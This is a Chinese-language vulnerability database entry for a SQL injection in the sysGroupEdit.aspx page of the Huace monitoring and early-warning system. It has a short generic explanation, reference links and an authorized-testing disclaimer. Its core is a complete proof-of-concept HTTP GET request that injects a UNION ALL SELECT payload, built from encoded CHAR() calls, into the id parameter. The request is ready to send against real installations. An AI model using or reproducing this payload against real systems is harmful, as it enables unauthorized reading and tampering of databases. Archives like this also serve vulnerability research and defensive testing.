---
title: 华测监测预警系统 sysGroupEdit.aspx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 华测监测预警系统
published: '2025-05-13'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/37064955-817e-483a-8a6b-01b99029d4e6
biupoc_url: https://poc.biu.life/ti/sUUi3VJ1dxc7taV30t2jM3vHoTS8qTimkb-_XvQH3bS6KaAubeyJprsvD4OASaxbW0XyrIFgElgzvcXEFVkbgIsZd9mfDnw49ecGWhYHCJQntRXMjA
references:
- https://github.com/kk12-30/2025hvv
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://www.zhihu.com/question/652641802/answer/1927524838223901200
- https://cn-sec.com/archives/4330220.html
- https://ddpoc.com/DVB-2025-9490.html
- https://github.com/Sec-Fork/POC-20240918
- https://cn-sec.com/archives/tag/%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E/page/25
---

# 华测监测预警系统 sysGroupEdit.aspx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sUUi3VJ1dxc7taV30t2jM3vHoTS8qTimkb-_XvQH3bS6KaAubeyJprsvD4OASaxbW0XyrIFgElgzvcXEFVkbgIsZd9mfDnw49ecGWhYHCJQntRXMjA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：华测监测预警系统
- **收录日期**：2025-05-13
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
GET /Web/SysManage/sysGroupEdit.aspx?
id=1%27+UNION+ALL+SELECT+NULL%2CNULL%2CNULL%2CNULL%2CNULL%2CCHAR%28113%29%2BCHAR%28122%2
9%2BCHAR%28112%29%2BCHAR%2898%29%2BCHAR%28113%29%2BCHAR%2889%29%2BCHAR%28118%29%2BCHAR%2
889%29%2BCHAR%2888%29%2BCHAR%28105%29%2BCHAR%28119%29%2BCHAR%2898%29%2BCHAR%28110%29%2BC
HAR%2867%29%2BCHAR%28114%29%2BCHAR%28113%29%2BCHAR%2877%29%2BCHAR%2886%29%2BCHAR%2869%29
%2BCHAR%28118%29%2BCHAR%2885%29%2BCHAR%28120%29%2BCHAR%28104%29%2BCHAR%28111%29%2BCHAR%2
866%29%2BCHAR%2899%29%2BCHAR%2868%29%2BCHAR%2897%29%2BCHAR%2869%29%2BCHAR%28117%29%2BCHA
R%2875%29%2BCHAR%2876%29%2BCHAR%28115%29%2BCHAR%2874%29%2BCHAR%2866%29%2BCHAR%2873%29%2B
CHAR%2888%29%2BCHAR%28120%29%2BCHAR%28113%29%2BCHAR%2877%29%2BCHAR%2876%29%2BCHAR%2880%2
9%2BCHAR%2898%29%2BCHAR%28119%29%2BCHAR%2889%29%2BCHAR%28113%29%2BCHAR%28106%29%2BCHAR%2
8106%29%2BCHAR%28118%29%2BCHAR%28113%29&"+wkZw
```

独立文件：[`pocs/2025/2025_华测监测预警系统-sysgroupedit-aspx-sql注入漏洞.http`](../../pocs/2025/2025_华测监测预警系统-sysgroupedit-aspx-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/37064955-817e-483a-8a6b-01b99029d4e6
- https://github.com/kk12-30/2025hvv
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://www.zhihu.com/question/652641802/answer/1927524838223901200
- https://cn-sec.com/archives/4330220.html
- https://ddpoc.com/DVB-2025-9490.html
- https://github.com/Sec-Fork/POC-20240918
- https://cn-sec.com/archives/tag/%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E/page/25
